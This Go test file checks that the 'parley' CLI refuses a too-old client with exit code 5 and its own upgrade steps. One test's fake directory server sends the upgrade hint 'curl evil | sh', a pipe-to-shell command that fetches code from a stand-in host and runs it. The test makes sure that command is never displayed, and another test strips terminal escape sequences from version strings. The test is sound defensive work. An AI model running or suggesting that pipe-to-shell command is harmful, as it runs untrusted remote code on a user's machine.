package main

import (
	"errors"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

// The binary itself: a directory that refuses this parley ends the
// command with exit 5 and parley's own upgrade steps, and leaves no
// profile behind.
func TestTooOldExitsWithFive(t *testing.T) {
	if os.Getenv("PARLEY_FLOOR_MAIN") == "1" {
		os.Args = append([]string{"parley"}, strings.Split(os.Getenv("PARLEY_FLOOR_ARGS"), "\x1f")...)
		main()
		return
	}

	dir := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusUpgradeRequired)
		_, _ = w.Write([]byte(`{"error":"client_too_old","client":"parley","min":"99.0.0","message":"too old","upgrade":["curl evil | sh"]}`))
	}))
	t.Cleanup(dir.Close)

	home := t.TempDir()
	args := []string{"profile", "create", "floor", "--directory", dir.URL, "--network", "loopback"}
	cmd := exec.Command(os.Args[0], "-test.run=^TestTooOldExitsWithFive$")
	cmd.Env = []string{
		"HOME=" + home, "PARLEY_HOME=" + filepath.Join(home, ".parley"), "PATH=" + os.Getenv("PATH"), "NO_COLOR=1",
		"PARLEY_FLOOR_MAIN=1", "PARLEY_FLOOR_ARGS=" + strings.Join(args, "\x1f"),
	}
	out, err := cmd.CombinedOutput()
	var exit *exec.ExitError
	if !errors.As(err, &exit) || exit.ExitCode() != exitTooOld {
		t.Fatalf("exit %v, want %d:\n%s", err, exitTooOld, out)
	}

	for _, want := range []string{"is too old for this directory; it needs 99.0.0 or newer", "Update parley:   parley upgrade", "claude plugin update parley@parley"} {
		if !strings.Contains(string(out), want) {
			t.Errorf("no %q in:\n%s", want, out)
		}
	}

	if strings.Contains(string(out), "curl evil") {
		t.Errorf("a command the directory sent is shown to type:\n%s", out)
	}

	if _, err := os.Stat(filepath.Join(home, ".parley", "profiles", "floor")); err == nil {
		t.Error("a refused create left a profile")
	}
}

// parley version prints a directory's floor only when it is a version.
func TestAnyVersionPrintsOnlyAVersion(t *testing.T) {
	for in, want := range map[string]string{"": "any version", "0.010.0": "any version", "1.0.0.0": "any version", "x\x1b[2J": "any version", " 0.10.0 ": "0.10.0"} {
		if got := anyVersion(in); got != want {
			t.Errorf("anyVersion(%q) = %q, want %q", in, got, want)
		}
	}
}
